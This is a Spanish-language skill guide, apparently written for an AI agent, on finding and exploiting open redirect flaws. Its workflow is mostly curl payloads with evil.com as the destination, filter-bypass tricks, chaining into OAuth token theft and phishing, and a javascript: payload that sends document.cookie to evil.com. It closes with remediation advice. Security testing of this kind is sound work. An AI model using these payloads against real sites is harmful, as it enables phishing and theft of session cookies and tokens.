---
name: testing-for-open-redirect-vulnerabilities
description: Identifica y explota vulnerabilidades de redirección abierta mediante el análisis de parámetros de redirección de URL
  (next, url, redirect, return, goto), la aplicación de técnicas de omisión y el encadenamiento de hallazgos
  en ataques de phishing o robo de tokens, utilizando Burp Suite/OWASP ZAP y Burp Collaborator. Utilícese al probar
  flujos de inicio y cierre de sesión, el tratamiento de redirect_uri de OAuth o la validación de redirecciones SSO.
domain: cybersecurity
subdomain: web-application-security
tags:
- open-redirect
- url-redirect
- phishing
- owasp
- url-validation
- redirect-bypass
- unvalidated-redirect
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1566
---

# Pruebas de vulnerabilidades de redirección abierta

## Cuándo utilizarlo
- Al probar flujos de inicio y cierre de sesión que redirigen a los usuarios a las URL especificadas
- Durante la evaluación de endpoints de autorización OAuth con parámetros redirect_uri
- Al auditar aplicaciones con parámetros de URL (next, url, redirect, return, goto, target)
- Durante una simulación de phishing para encadenar redirecciones abiertas con la captura de credenciales
- Al probar implementaciones SSO en busca de debilidades de validación de redirecciones

## Requisitos previos
- Burp Suite u OWASP ZAP para interceptar solicitudes de redirección
- Colección de cargas útiles para omitir redirecciones abiertas
- Dominio externo o Burp Collaborator para confirmar la redirección
- Comprensión de los esquemas de análisis y codificación de URL
- Navegador con herramientas de desarrollo para observar las cadenas de redirección
- Conocimiento de los códigos de estado de redirección HTTP 301/302/303/307/308


> **Aviso legal:** Esta habilidad es únicamente para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no son de su propiedad o para los que no tiene permiso escrito para realizar pruebas es ilegal y puede infringir las leyes de fraude informático.

## Flujo de trabajo

### Paso 1 - Identificar parámetros de redirección
```bash
# Common redirect parameter names to test:
# ?url= ?redirect= ?next= ?return= ?returnUrl= ?goto= ?target=
# ?dest= ?destination= ?redir= ?redirect_uri= ?continue= ?view=

# Search for redirect parameters in the application
# Use Burp Suite to crawl and identify all parameters

# Test basic redirect
curl -v "http://target.com/login?next=https://evil.com"
curl -v "http://target.com/logout?redirect=https://evil.com"
curl -v "http://target.com/oauth/authorize?redirect_uri=https://evil.com"
```


### Paso 2 - Probar cargas útiles básicas de redirección abierta
```bash
# Direct external URL
curl -v "http://target.com/redirect?url=https://evil.com"

# Protocol-relative URL
curl -v "http://target.com/redirect?url=//evil.com"

# URL with @ symbol (userinfo abuse)
curl -v "http://target.com/redirect?url=https://target.com@evil.com"

# Backslash-based redirect
curl -v "http://target.com/redirect?url=https://evil.com\@target.com"

# Null byte injection
curl -v "http://target.com/redirect?url=https://evil.com%00.target.com"
```


### Paso 3 - Aplicar técnicas de omisión de validación
```bash
# Subdomain confusion bypass
curl -v "http://target.com/redirect?url=https://target.com.evil.com"
curl -v "http://target.com/redirect?url=https://evil.com/target.com"

# URL encoding bypass
curl -v "http://target.com/redirect?url=https%3A%2F%2Fevil.com"
curl -v "http://target.com/redirect?url=%68%74%74%70%73%3a%2f%2f%65%76%69%6c%2e%63%6f%6d"

# Double URL encoding
curl -v "http://target.com/redirect?url=%2568%2574%2574%2570%253A%252F%252Fevil.com"

# Mixed case protocol
curl -v "http://target.com/redirect?url=HtTpS://evil.com"

# CRLF injection in redirect
curl -v "http://target.com/redirect?url=%0d%0aLocation:%20https://evil.com"

# JavaScript protocol
curl -v "http://target.com/redirect?url=javascript:alert(document.domain)"

# Data URI
curl -v "http://target.com/redirect?url=data:text/html,<script>alert(1)</script>"
```


### Paso 4 - Probar redirecciones basadas en rutas
```bash
# Relative path injection
curl -v "http://target.com/redirect?url=/\evil.com"
curl -v "http://target.com/redirect?url=/.evil.com"

# Path traversal with redirect
curl -v "http://target.com/redirect?url=/../../../evil.com"

# Fragment-based bypass
curl -v "http://target.com/redirect?url=https://evil.com#target.com"

# Parameter pollution for redirect
curl -v "http://target.com/redirect?url=https://target.com&url=https://evil.com"
```


### Paso 5 - Encadenar con otras vulnerabilidades
```bash
# Chain with OAuth for token theft
# Step 1: Find open redirect on target.com
# Step 2: Use it as redirect_uri in OAuth flow
curl -v "http://target.com/oauth/authorize?client_id=CLIENT&redirect_uri=http://target.com/redirect?url=https://evil.com&response_type=code"

# Chain with phishing
# Create convincing phishing page at evil.com
# Use open redirect: http://target.com/redirect?url=https://evil.com/login
# Victim sees target.com in the initial URL

# Chain with XSS via javascript: protocol
curl -v "http://target.com/redirect?url=javascript:fetch('https://evil.com/?c='+document.cookie)"
```


### Paso 6 - Automatizar las pruebas de redirección abierta
```bash
# Use OpenRedireX for automated testing
python3 openredirex.py -l urls.txt -p payloads.txt --keyword FUZZ

# Use gf tool to extract redirect parameters from URLs
cat urls.txt | gf redirect | sort -u > redirect_params.txt

# Mass test with nuclei
echo "http://target.com" | nuclei -t http/vulnerabilities/generic/open-redirect.yaml

# Test with ffuf
ffuf -w open-redirect-payloads.txt -u "http://target.com/redirect?url=FUZZ" -mr "Location: https://evil"
```


## Conceptos clave

| Concepto | Descripción |
|---------|-------------|
| Redirección no validada | La aplicación redirige a una URL proporcionada por el usuario sin comprobar el destino |
| Inconsistencia en el análisis de URL | Distintas bibliotecas analizan las URL de forma diferente, lo que permite omisiones |
| URL relativa al protocolo | Uso del prefijo // para redirigir heredando el protocolo actual |
| Abuso de userinfo | Uso del símbolo @ para hacer que una URL parezca pertenecer a un dominio de confianza |
| Cadena de redirecciones abiertas | Combinación de varias redirecciones abiertas o encadenamiento con otras vulnerabilidades |
| Redirección basada en DOM | JavaScript del lado del cliente realiza una redirección usando una entrada controlada por el atacante |
| Redirección mediante meta refresh | Una etiqueta meta HTML realiza la redirección sin un 302 del lado del servidor |

## Herramientas y sistemas

| Herramienta | Propósito |
|------|---------|
| OpenRedireX | Herramienta automatizada para probar vulnerabilidades de redirección abierta |
| Burp Suite | Proxy HTTP para interceptar y modificar parámetros de redirección |
| gf (tomnomnom) | Comparador de patrones para extraer parámetros de redirección de listas de URL |
| nuclei | Escáner basado en plantillas con plantillas de detección de redirecciones abiertas |
| ffuf | Fuzzer para probar masivamente cargas útiles de parámetros de redirección |
| OWASP ZAP | Escáner automatizado con detección de redirecciones abiertas |

## Escenarios comunes

1. **Amplificación de phishing** - Usar una redirección abierta en un dominio de confianza para dar credibilidad a URL de phishing dirigidas a usuarios
2. **Robo de tokens OAuth** - Explotar una redirección abierta como redirect_uri en flujos OAuth para robar códigos de autorización y tokens de acceso
3. **Omisión de SSO** - Redirigir respuestas de autenticación SSO a servidores controlados por el atacante para capturar tokens de sesión
4. **XSS mediante redirección** - Encadenar una redirección abierta con el protocolo javascript: para lograr secuencias de comandos entre sitios
5. **Filtración del Referer** - Usar una redirección abierta para filtrar tokens sensibles en encabezados Referer al redirigir a sitios externos

## Formato de salida
```
## Open Redirect Assessment Report
- **Target**: http://target.com
- **Vulnerable Parameters Found**: 3
- **Bypass Techniques Required**: URL encoding, userinfo abuse

### Findings
| # | Endpoint | Parameter | Payload | Impact |
|---|----------|-----------|---------|--------|
| 1 | /login | next | //evil.com | Phishing |
| 2 | /oauth/authorize | redirect_uri | https://target.com@evil.com | Token Theft |
| 3 | /logout | return | https://evil.com%00.target.com | Session Redirect |

### Remediation
- Implement allowlist of permitted redirect destinations
- Validate redirect URLs server-side using strict URL parsing
- Reject any redirect URL containing external domains
- Use indirect reference maps instead of direct URL parameters
```

